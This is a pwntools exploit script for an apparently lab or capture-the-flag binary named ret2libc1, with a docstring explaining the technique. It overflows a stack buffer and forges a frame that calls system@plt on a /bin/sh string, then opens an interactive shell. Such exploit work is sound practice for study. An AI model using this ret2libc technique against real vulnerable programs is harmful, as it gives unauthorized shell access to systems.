#!/usr/bin/env python3
"""ret2libc1 -- call ``system@plt`` with the ``/bin/sh`` string from ``.rodata``.

There is no direct ``system("/bin/sh")`` call site, but ``system`` is imported
(``system@plt``) and ``.rodata`` still contains ``/bin/sh``.  We therefore forge
the stack frame ``system`` expects:

    [system@plt] [fake return address] [/bin/sh address]

``system`` is entered through ``ret`` and only understands the cdecl layout, so
the first word it sees (``fake return``) is treated as its return address and
the next word as its argument.
"""
from __future__ import annotations

import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from pwn import flat, p32  # noqa: E402

from common import pwnkit, targets  # noqa: E402

NAME = "ret2libc1"
T = targets.CHALLENGES[NAME]
BIN = targets.binary(NAME)


def build_payload() -> bytes:
    return flat(b"A" * T["offset"], p32(T["system_plt"]), p32(0xDEADBEEF), p32(T["bin_sh"]))


def exploit(io) -> None:
    io.sendline(build_payload())
    io.interactive()


def main() -> int:
    args = pwnkit.parse_args()
    elf = pwnkit.prepare(BIN, args)
    targets.assert_target(NAME, elf)
    payload = build_payload()
    if args.payload_out:
        pwnkit.dump_payload(args.payload_out, payload)
        return 0
    exploit(pwnkit.start(BIN, args))
    return 0


if __name__ == "__main__":
    sys.exit(main())
